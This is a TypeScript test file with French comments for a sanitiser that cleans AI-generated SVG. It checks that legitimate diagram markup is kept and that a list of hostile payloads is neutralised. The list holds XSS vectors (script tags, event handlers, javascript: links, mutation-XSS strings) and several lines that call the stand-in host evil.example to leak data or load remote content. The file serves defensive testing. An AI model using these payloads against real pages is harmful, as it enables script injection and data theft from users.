// Tests du sanitiseur SVG (SVG produit par le LLM, donc potentiellement sous l'influence d'un
// contexte empoisonné) : schémas légitimes conservés, charges hostiles neutralisées.
import { describe, it, expect } from 'vitest';
import { sanitizeSvgMarkup } from './svg-sanitizer';

function parse(svg: string) {
  const doc = new DOMParser().parseFromString(svg, 'text/html');
  const all = Array.from(doc.body.querySelectorAll('*'));
  return {
    tags: all.map((e) => e.tagName.toLowerCase()),
    attrs: all.flatMap((e) => Array.from(e.attributes).map((a) => [a.name.toLowerCase(), a.value] as const)),
  };
}

const LEGIT = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 160">
  <defs>
    <linearGradient id="g" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#eee"/><stop offset="1" stop-color="#ccc"/></linearGradient>
    <marker id="arrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0L10 5L0 10z" fill="#333"/></marker>
    <symbol id="dot" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></symbol>
    <clipPath id="c"><rect width="50" height="50"/></clipPath>
  </defs>
  <rect class="box" x="10" y="10" width="120" height="60" rx="6" fill="url(#g)" stroke="#333" style="stroke-width:2"/>
  <text x="20" y="45" font-size="14" text-anchor="start">Étape 1</text>
  <line x1="130" y1="40" x2="200" y2="40" stroke="#333" stroke-width="2" marker-end="url(#arrow)"/>
  <use href="#dot" x="210" y="20" width="20" height="20"/>
  <g transform="translate(240 60)" clip-path="url(#c)"><polygon points="0,0 20,0 10,15" fill="#333"/></g>
</svg>`;

describe('sanitizeSvgMarkup — SVG légitime', () => {
  it("conserve la structure d'un schéma usuel", () => {
    const out = sanitizeSvgMarkup(LEGIT);
    const r = parse(out);
    for (const t of ['svg', 'defs', 'lineargradient', 'stop', 'marker', 'path', 'symbol', 'clippath', 'rect', 'text', 'line', 'use', 'g', 'polygon', 'circle']) {
      expect(r.tags, `<${t}> conservé`).toContain(t);
    }
    const names = r.attrs.map(([n]) => n);
    for (const a of ['viewbox', 'markerwidth', 'stop-color', 'marker-end', 'text-anchor', 'transform', 'clip-path', 'points', 'fill', 'rx']) {
      expect(names, `attribut ${a}`).toContain(a);
    }
    expect(r.attrs.some(([n, v]) => n === 'href' && v === '#dot')).toBe(true);
    expect(r.attrs.some(([n, v]) => n === 'style' && v.includes('stroke-width'))).toBe(true);
  });

  it('ajoute xmlns pour que le SVG reste valide une fois téléchargé seul', () => {
    expect(sanitizeSvgMarkup('<svg><rect/></svg>')).toContain('xmlns="http://www.w3.org/2000/svg"');
  });
});

describe('sanitizeSvgMarkup — charges hostiles', () => {
  const PAYLOADS: Record<string, string> = {
    script: '<svg><script>alert(1)</script><rect/></svg>',
    onload: '<svg onload="alert(1)"><rect onclick="alert(1)"/></svg>',
    'onload sans guillemets': '<svg/onload=alert(1)><rect/></svg>',
    foreignObject: '<svg><foreignObject><iframe src="https://evil.example"></iframe><body onload=alert(1)></foreignObject></svg>',
    'a javascript': '<svg><a href="javascript:alert(1)"><text>x</text></a></svg>',
    'a javascript avec saut de ligne': '<svg><a href="java&#10;script:alert(1)"><text>x</text></a></svg>',
    'a xlink': '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
    'use externe': '<svg><use href="https://evil.example/x.svg#a"/></svg>',
    'use data': '<svg><use href="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+"/></svg>',
    'use xlink externe': '<svg><use xlink:href="https://evil.example/x.svg#a"/></svg>',
    'set/animate': '<svg><a><set attributeName="href" to="javascript:alert(1)"/><text>x</text></a></svg>',
    animate: '<svg><rect><animate attributeName="href" values="javascript:alert(1)"/></rect></svg>',
    image: '<svg><image href="https://evil.example/?d=secret"/></svg>',
    'css import': '<svg><style>@import url(https://evil.example/x.css);.a{fill:red}</style></svg>',
    'css url externe': '<svg><rect style="fill:url(https://evil.example/x)"/></svg>',
    'css expression': '<svg><rect style="width:expression(alert(1))"/></svg>',
    'css position': '<svg><rect style="position:fixed;z-index:99999;width:100%"/></svg>',
    'mXSS style': '<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>',
    'mXSS style html': '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
    'mXSS desc': '<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></desc></svg>',
    'mXSS title': '<svg><title><style></title><img src=x onerror=alert(1)></style></svg>',
    iframe: '<svg><iframe src="https://evil.example"></iframe></svg>',
  };

  for (const [name, payload] of Object.entries(PAYLOADS)) {
    it(`neutralise : ${name}`, () => {
      const out = sanitizeSvgMarkup(payload);
      const r = parse(out);
      for (const bad of ['script', 'iframe', 'foreignobject', 'animate', 'set', 'image', 'img', 'a', 'body', 'embed', 'object', 'style', 'desc', 'title']) {
        expect(r.tags, `balise <${bad}>`).not.toContain(bad);
      }
      for (const [n, v] of r.attrs) {
        expect(n, 'attribut on*').not.toMatch(/^on/);
        const norm = v.replace(/[\u0000-\u0020]/g, '').toLowerCase();
        expect(norm).not.toMatch(/javascript:|data:|expression\(|@import|position:/);
        if (n === 'href' || n === 'xlink:href') expect(v.trim().startsWith('#')).toBe(true);
      }
      expect(out).not.toContain('evil.example');
    });
  }

  it("refuse un contenu sans <svg> (lève une erreur)", () => {
    expect(() => sanitizeSvgMarkup('<img src=x onerror=alert(1)>')).toThrow();
    expect(() => sanitizeSvgMarkup('<p>pas de svg</p>')).toThrow();
  });
});
